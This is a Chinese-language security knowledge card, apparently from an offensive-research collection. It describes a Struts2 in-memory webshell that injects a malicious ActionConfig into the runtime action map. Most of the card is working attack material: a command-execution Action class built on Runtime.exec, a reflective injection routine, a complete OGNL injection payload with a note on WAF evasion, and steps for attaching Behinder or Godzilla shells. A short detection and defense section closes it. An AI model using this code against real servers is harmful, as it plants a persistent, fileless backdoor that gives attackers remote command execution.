---
id: web-java-framework-struts2-actionconfig-memshell
title: Struts2 Action 内存马：运行时配置 namespaceActionConfigs 注入恶意 ActionConfig 与 WebApp 类加载器定义恶意 Action 类
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-runtime-actionconfig-memshell
aliases:
- Struts2 内存马
- Struts2 Action 内存马
- namespaceActionConfigs 注入
- RuntimeConfigurationImpl 注入
- ActionConfig 动态注册
- OGNL 注入内存马
- '#this.class.getClassLoader()'
tags:
- java
- struts2
- memshell
- ognl
- classloader
- actionconfig
- defineclass
- persistence
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V757
  verified_at: '2026-11-14T13:45:35+08:00'
  notes: '已对照原文与 img/01-18 核对：图01 struts.xml（login111→UserAction.test2、test016）、图02-04 Action 内注入 /she.action?c=whoami 回显 f0ng、图07 ClassCastException（同名 ActionConfig 不能强转，Tomcat/8.5.54）、图09-12 #request/#this 打印与 #this.class.getClassLoader()=ParallelWebappClassLoader（与 TCCL 一致）、图14 /onlysecurity?c=whoami 回显 f0ng、图16 反编译 Cmd.execute 源码（Runtime.exec(request.getParameter("c")) 回显）均与卡片一致。已修正两处：图17-18 客户端为冰蝎（Behinder）而非哥斯拉，卡内 3 处『哥斯拉连接』改为『冰蝎连接』；原理中 namespaceActionConfigs→m 的层级描述改为『m 保存 namespace→内层 action Map，内层 Map 为 LinkedHashMap<action名,ActionConfig>』以贴合原文 obj5.get("")/("/") 取 LinkedHashMap 的代码。原文仅标注环境 Tomcat 8.5.54/示例 war，未显式标注 Struts2 受影响版本，不设 affected_versions；dedup 无同链（本人 draft 自身，其余 related）；frontmatter 无 sources/source_url。未验证点：未复跑注入链。'
---

## 一句话结论

在 Struts2 应用中已有代码执行（Action 方法内 Java 代码或 OGNL 表达式）后，可反射沿 `ActionContext.actionInvocation → proxy → configuration → runtimeConfiguration → namespaceActionConfigs → 内层 m` 拿到运行时 Action 映射表，把一个指向恶意 Action 类的 `ActionConfig` 以新 action 名 put 进去，并在 WebApp 类加载器（`ParallelWebappClassLoader`，OGNL 中可用 `#this.class.getClassLoader()` 取得）中 `defineClass` 恶意类，即可在不改 struts.xml、不落文件的情况下新增一个内存 Action 后门；请求该 action 名即执行恶意逻辑（原文以冰蝎连接、`?c=whoami` 回显验证）。

## 原理

- **Struts2 的动作表在运行时配置里**：请求某个 action 时，`Dispatcher.serviceAction` → `DefaultActionProxyFactory.createActionProxy` → `StrutsActionProxy.prepare`，最终由 `RuntimeConfigurationImpl` 按 namespace + action 名查找 `ActionConfig`（内部结构为 `namespaceActionConfigs`（Map），其实现类内部字段 `m`（Map）保存「namespace → 内层 action Map」的映射，每个 namespace 对应的内层 Map 是保存「action 名 → ActionConfig」的 `LinkedHashMap`），再用 `ActionConfig` 的 className 反射实例化 Action 并调用其 method。因此运行时往这个 Map 里加一条「新 action 名 → 指向任意类的 ActionConfig」，等价于注册了一个新的路由处理类——这就是 Struts2 层的内存马。
- **完整反射链**（Action 代码或 OGNL 中一致）：`com.opensymphony.xwork2.ActionContext` 的静态 ThreadLocal `actionContext` → `getActionInvocation()` → `ActionInvocation` 的 `proxy` 字段（`StrutsActionProxy`）→ 其父类 `configuration` 字段（`DefaultConfiguration`）→ `runtimeConfiguration`（`RuntimeConfigurationImpl`）→ `namespaceActionConfigs`（Map）→ 其实现类字段 `m`（Map）→ 得到内层 action 映射；随后 `put(actionName, new ActionConfig(...))`。
- **恶意 Action 类**：构造一个带 `execute()`（或 ActionConfig 指定方法名的方法）的类，在其中从 `ActionContext.getContext()` 取 `com.opensymphony.xwork2.dispatcher.HttpServletRequest/Response`，读取请求参数执行命令并回显；原文的 `Cmd.execute()` 即用 `Runtime.exec(request.getParameter("c"))` 回显结果。把该类以 base64 内嵌，用 `ClassLoader.defineClass` 定义到当前 WebApp 类加载器后，容器即可按 className 实例化并调用。
- **类身份坑（原文核心教训）**：JVM 中类的身份 = 全限定名 + 定义它的 ClassLoader。若把 `com.opensymphony.xwork2.config.entities.ActionConfig` 重新定义进子类加载器（原文曾用 `URLClassLoader`/`SecureClassLoader.defineClass`），内层 Map 里放入的就是子加载器版本的 ActionConfig，容器 `findActionConfigInNamespace/getActionConfig` 强转时报 `java.lang.ClassCastException: com.opensymphony.xwork2.config.entities.ActionConfig cannot be cast to com.opensymphony.xwork2.config.entities.ActionConfig`——类名一模一样却不可强转。正确做法是绝不重定义框架类，只定义恶意 Action 类，并用 WebApp 类加载器（请求线程 TCCL）定义，使 `Class.forName("...ActionConfig")` 经父委托解析到容器自身的类。
- **OGNL 入口的两个障碍与解法**：纯 OGNL 表达式注入内存马时（a）OGNL 中无法直接 `new Thread`/复杂语句，功能须放进恶意类；（b）若把全部逻辑放进独立类加载器加载的类，该类看不到 `ActionContext`（ClassNotFoundException）。原文的解法是用 OGNL 特殊变量 `#this`（当前类）取 `#this.class.getClassLoader()`，得到与 Action 执行时相同的 `ParallelWebappClassLoader`；再 `new java.net.URLClassLoader(new URL[]{new URL("file:/path/")}, #this.class.getClassLoader())` 加载磁盘上的引导类 `hello`（URLClassLoader 以 WebApp 加载器为父），引导类内部用 TCCL `defineClass` 恶意 Action 类并通过 `Class.forName` 取得正确版本的 ActionConfig 完成注入。`#this.class.getClassLoader()` 的返回结果与 Action 内 `Thread.currentThread().getContextClassLoader()` 完全一致（原文调试对比确认）。
- **OGNL 下自定义类执行原语**：即便不做内存马，上述「`URLClassLoader(file, #this.class.getClassLoader())` + `loadClass + getDeclaredMethods()[0].invoke("main", ...)`」也可在只拿 OGNL 执行权时加载攻击者放置的任意 class 并调用其方法；原文用 `hello` 类的构造器执行 `ping` 命令，平台记录到 DNS 请求，证明自定义类代码在目标 JVM 执行（前提是目标上存在可读的恶意 class 文件）。
- **键名坑**：注入时若当前应用 context 带后缀，内层 namespace Map 的键是 `""`；无后缀（根 namespace）时为 `"/"`，用错则注入不生效（原文实测坑点）。
- **隐蔽性**：仅在 JVM 内存中新增一条运行时 action 映射与一个无文件的类，struts.xml 与部署目录不变；进程重启即失效。

## 触发条件

- 目标为使用 XWork/Struts2 的动作型 Web 应用（原文环境 Tomcat 8.5.54 + Struts2 示例应用，含 S2-016 风格测试环境；不同版本内部字段名可能变化，需按版本适配）。
- 攻击者已能在应用内执行代码：入口可以是任意 Action 方法中的 Java 代码（如已有的上传/表达式注入落地类），或 S2 系列 OGNL 表达式注入（能求值 `#context`、`#this` 等变量）。
- OGNL 入口变体要求目标路径上存在可读的恶意 class 文件（需事先通过文件写入漏洞落地，或用已有文件）；Java 代码入口变体直接用 base64 + defineClass，无文件需求。
- 注入的 action 名与 namespace 未被占用；类加载器 TCCL 为 WebApp 加载器（常规请求/S2 求值线程满足）。
- 框架运行时配置未被改写为不可变结构，且无 RASP 拦截对 `namespaceActionConfigs`/`runtimeConfiguration` 的反射访问。

## 利用步骤

1. 确认入口：Action 方法内代码执行，或 OGNL 表达式注入（S2 漏洞）；后者先验证 `#this.class.getClassLoader()` 可打印出 `ParallelWebappClassLoader`。
2. 准备恶意 Action 类（如 `Cmd`）：方法内从 ActionContext 取 request/response，按参数执行命令并回显；编译后 base64 内嵌。
3. 取运行时配置：反射 `ActionContext` 静态 ThreadLocal → `getActionInvocation()` → `proxy` → 父类 `configuration` → `runtimeConfiguration` → `namespaceActionConfigs` → 内层 `m`，得到 namespace 对应的 action Map（根 namespace 键为 `""` 或 `"/"`，按应用 context 后缀选择）。
4. 定义恶意类：在 WebApp 类加载器（请求线程 TCCL；OGNL 中为 `#this.class.getClassLoader()`）上反射调用 `ClassLoader.defineClass(byte[], int, int)`；不要重定义 `ActionConfig` 等框架类。
5. 构造 `ActionConfig`（原文使用 3 参构造，传 `("f0ng","onlysecurity","com.demo.action.Cmd")`），`put` 进第 3 步得到的 action Map，键为新 action 名（如 `onlysecurity`）。
6. 请求新 action 验证，如 `GET /onlysecurity?c=whoami`（原文回显 `f0ng`）；OGNL 变体先通过 URLClassLoader 加载磁盘引导类，由引导类完成第 3-5 步。
7. 需要交互式控制时，把恶意 Action 类换成冰蝎/哥斯拉的 Action 形态 payload，客户端连接对应 `/<action>.action`（原文以冰蝎连接 `http://host:8081/f0ng.action`、密码 `f0ng` 成功执行 `whoami`）。

## PoC

恶意 Action 类（原文 `com.demo.action.Cmd`，回显 `c` 参数命令）：

```java
public class Cmd {
    public String execute() throws Exception {
        HttpServletRequest request = (HttpServletRequest) ActionContext.getContext()
                .get("com.opensymphony.xwork2.dispatcher.HttpServletRequest");
        HttpServletResponse response = (HttpServletResponse) ActionContext.getContext()
                .get("com.opensymphony.xwork2.dispatcher.HttpServletResponse");
        response.getWriter().println(new Scanner(Runtime.getRuntime()
                .exec(request.getParameter("c")).getInputStream())
                .useDelimiter("\\A").next());
        response.getWriter().flush();
        return null;
    }
}
```

注入核心（Java 代码入口；字段名按目标版本核对，GetField 为沿继承链 `getDeclaredField + setAccessible` 工具）：

```java
Field f = Class.forName("com.opensymphony.xwork2.ActionContext")
        .getDeclaredField("actionContext");           // static ThreadLocal<ActionContext>
f.setAccessible(true);
ActionContext con = (ActionContext) ((ThreadLocal<?>) f.get(null)).get();
Object inv  = con.getActionInvocation();
Object obj  = GetField(inv, "proxy");
Object obj2 = GetField(GetField(obj, "configuration"), "runtimeConfiguration");
Map obj4 = (Map) GetField(obj2, "namespaceActionConfigs");
Map obj5 = (Map) GetField(obj4, "m");                       // 内层 action 名 -> ActionConfig
LinkedHashMap o1 = (LinkedHashMap) obj5.get("");            // 带 context 后缀用 ""；根 namespace 用 "/"
// 先把 base64 的 Cmd.class 用 TCCL 的 ClassLoader.defineClass 定义进 WebApp 加载器
Constructor<?> c = Class.forName("com.opensymphony.xwork2.config.entities.ActionConfig")
        .getDeclaredConstructor(String.class, String.class, String.class);
c.setAccessible(true);
o1.put("onlysecurity", c.newInstance("f0ng", "onlysecurity", "com.demo.action.Cmd"));
```

OGNL 入口变体（在目标机放置引导类 `hello.class` 后发送；原文通过字符串拼接拆分类名以绕 WAF，此处为可读形式）：

```text
redirect:http://www.baidu.com${#req=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletRequest'),
#resp=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse'),#ot=#resp.getWriter(),
#inv=#context.get('com.opensymphony.xwork2.ActionContext.actionInvocation'),
#f2=#inv.getClass().getDeclaredField('proxy'),#f2.setAccessible(true),#obj=#f2.get(#inv),
#f3=#obj.getClass().getSuperclass().getDeclaredField('configuration'),#f3.setAccessible(true),#obj2=#f3.get(#obj),
#f4=#obj2.getClass().getDeclaredField('runtimeConfiguration'),#f4.setAccessible(true),#obj3=#f4.get(#obj2),
#f5=#obj3.getClass().getDeclaredField('namespaceActionConfigs'),#f5.setAccessible(true),#obj4=#f5.get(#obj3),
#f6=#obj4.getClass().getDeclaredField('m'),#f6.setAccessible(true),#obj5=#f6.get(#obj4),
#bb0=new java.net.URL[]{new java.net.URL('file:/path/to/classes/')},
#cc0=new java.net.URLClassLoader(#bb0,#this.class.getClassLoader()),#cc1=#cc0.loadClass('hello'),
#cc1.getDeclaredMethods()[0].invoke('main',new java.lang.String[]{'a'},#obj5),#ot.flush(),#ot.close()}
```

验证：

```http
GET /onlysecurity?c=whoami HTTP/1.1
Host: target:8081
```

回显命令结果；原文明测 `f0ng`，另一注入 action `/she.action?c=whoami` 同样回显，并可用冰蝎连接 `/f0ng.action`。

## 变体与关联

- **入口变体**：Action 方法内直接执行注入代码；或纯 OGNL 表达式（`#this.class.getClassLoader()` 取 WebApp 加载器 + URLClassLoader 加载磁盘引导类）——后者在只拿到 OGNL 求值权、无法直接新增 Java 方法时使用。
- **马类型变体**：把 `Cmd` 换成冰蝎/哥斯拉的 Action 形态 payload 即为交互式内存马；也可配合 `ActionConfig` 的 method 名指向其他方法。
- **类加载器变体**：原文早期尝试用独立 `URLClassLoader`/`SecureClassLoader` 定义 `ActionConfig` 与逻辑类，分别触发 `ClassNotFoundException: ActionContext` 与同名类 `ClassCastException`；正解是全部定义/解析在 WebApp 加载器中进行。类加载器选择原则参见 `[[web-java-classloader-memshell-webapp-loader-selection]]`。
- **层次区别**：本卡是框架层内存马（Struts2 运行时路由表），与容器层 Filter/Servlet/Listener 内存马（如 `[[web-java-component-tomcat-dynamic-filter-memshell]]`、`[[web-java-component-glassfish-filter-memshell-webmodule]]`）注入点与触发方式不同；与 `[[web-java-framework-struts2-actionproxy-ognl-injection]]`（URL 路由值流入 OGNL 的 RCE 漏洞）互为前后利用关系——本卡是其代码执行后的持久化手法之一。
- **辅助技巧**：OGNL 中 `#context`、`#this` 与调试输出（`#ot.println(#this.class.getClassLoader())`）可用于确认类加载器与环境；外部 base64 转 class 可用 poc2jar 等工具导出。

## 检测与防御

- 检测：运行期比对 `RuntimeConfigurationImpl.namespaceActionConfigs` 中的 action 与 struts.xml/注解声明的 action，出现未知 action 名或 className 指向无 `CodeSource` 的类即告警；JVM 类列表中出现无对应 class 文件、由 WebApp 加载器定义的 Action 类；监控对 `runtimeConfiguration`/`namespaceActionConfigs` 私有字段的反射访问与 `ClassLoader.defineClass` 调用。
- 流量侧：新出现的 `.action` 路由（如 `/onlysecurity`、`/f0ng.action`）携带 `c`/`cmd` 参数并返回命令输出；冰蝎/哥斯拉特征请求体与固定 Cookie/头。
- 防御：修复 Struts2 OGNL 注入与文件写入入口（S2 系列补丁、上传校验）；升级并最小化 OGNL 求值能力；部署 RASP/Java Agent 巡检内存马（运行时 action 表、defineClass 调用、异常反射）；限制应用服务器文件目录可写性，避免攻击者放置引导 class；重启可清除，但应完成排查后再上线。
